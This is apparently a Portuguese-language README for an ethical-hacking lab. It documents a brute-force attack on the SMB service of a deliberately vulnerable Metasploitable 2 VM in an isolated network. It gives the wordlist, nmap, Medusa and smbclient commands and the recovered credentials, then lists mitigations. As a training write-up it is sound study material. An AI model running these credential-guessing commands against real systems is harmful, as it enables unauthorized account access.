# Simulando um Ataque de Força Bruta de Senhas com Medusa e Kali Linux

Laboratório de Ethical Hacking: ataque de **força bruta** controlado contra o
protocolo **SMB** de uma máquina intencionalmente vulnerável (Metasploitable 2),
usando o **Medusa** no **Kali Linux**.

> ⚠️ **Uso autorizado somente.** Todo o laboratório foi executado em ambiente
> isolado (rede *host-only*), contra uma VM de propósito vulnerável e de minha
> propriedade. Aplicar estas técnicas contra sistemas de terceiros sem permissão
> é crime (Art. 154-A do Código Penal).

---

## 🎯 Objetivo

Compreender, na prática, a lógica de "tentativa e erro" usada para comprometer
credenciais fracas em serviços mal configurados, e por que o domínio de
ferramentas clássicas continua essencial mesmo na era do MFA.

## 🧪 Ambiente

| Componente        | Descrição                                            |
|-------------------|------------------------------------------------------|
| Hipervisor        | Oracle VirtualBox                                    |
| Máquina de ataque | Kali Linux                                           |
| Alvo              | Metasploitable 2 (Linux, Samba 3.0.20)               |
| Rede              | *Host-only* isolada — `192.168.56.0/24` (DHCP)       |
| Ferramentas       | `nmap`, `medusa`, `smbclient`                        |

- Kali: adaptador NAT (internet) + adaptador Host-Only (laboratório)
- Metasploitable: adaptador Host-Only
- Credenciais padrão do alvo: `msfadmin:msfadmin`

---

## 🔧 Etapas executadas

### 1. Criação das wordlists

Listas de usuários e senhas comuns para alimentar o ataque:

```bash
printf 'msfadmin\nroot\nadmin\nuser\nservice\npostgres\n' > u.txt
printf 'msfadmin\npassword\n123456\nroot\nadmin\nservice\n' > s.txt
```

### 2. Descoberta do alvo (nmap)

Varredura da rede host-only procurando hosts com SMB (portas 139/445) abertas:

```bash
nmap -p 139,445 --open 192.168.56.0/24
```

**Resultado:** alvo identificado em **`192.168.56.102`** com as portas
`139/tcp (netbios-ssn)` e `445/tcp (microsoft-ds)` abertas.

### 3. Força bruta no SMB (Medusa)

Teste de todas as combinações usuário × senha no módulo `smbnt`:

```bash
medusa -h 192.168.56.102 -U u.txt -P s.txt -M smbnt
```

**Resultado:**

```
ACCOUNT FOUND: [smbnt] Host: 192.168.56.102 User: msfadmin
Password: msfadmin [SUCCESS (ADMIN$ - Access Allowed)]
```

| Flag | Significado                 |
|------|-----------------------------|
| `-h` | host alvo                   |
| `-U` | arquivo de usuários         |
| `-P` | arquivo de senhas           |
| `-M` | módulo do serviço (`smbnt`) |

### 4. Validação do acesso (smbclient)

Confirmação de que a credencial quebrada realmente funciona:

```bash
smbclient -L //192.168.56.102/ -U msfadmin%msfadmin
```

**Resultado:** autenticação bem-sucedida e listagem dos compartilhamentos
(`tmp`, `opt`, `msfadmin`, `ADMIN$`, `IPC$`...), confirmando o comprometimento.

---

## 📊 Conclusão

O ataque foi bem-sucedido em segundos porque o alvo combinava **senha fraca**
(`msfadmin/msfadmin`) com **SMB mal configurado**. Isso demonstra, na prática,
o impacto de credenciais corporativas vulneráveis.

### Mitigações

- **Senhas fortes** e únicas
- **MFA** (Múltiplo Fator de Autenticação)
- **Bloqueio de conta** após N tentativas (derruba a força bruta;
  por isso o *password spraying* — uma senha contra vários usuários — é usado
  para fugir do bloqueio)
- **Mínimo privilégio**
- **Monitoramento** e alertas de tentativas de login

### Limitações do Medusa

Ferramentas de força bruta geram muito "ruído" (tráfego/logs), disparam
bloqueios de conta e são ineficazes contra senhas fortes + MFA — por isso são
mais úteis em auditorias de ambientes legados e mal configurados.

---

## 📁 Arquivos

- `lab_bruteforce.sh` — script que automatiza a cadeia completa do laboratório
- `usuarios.txt` / `senhas.txt` — wordlists de exemplo
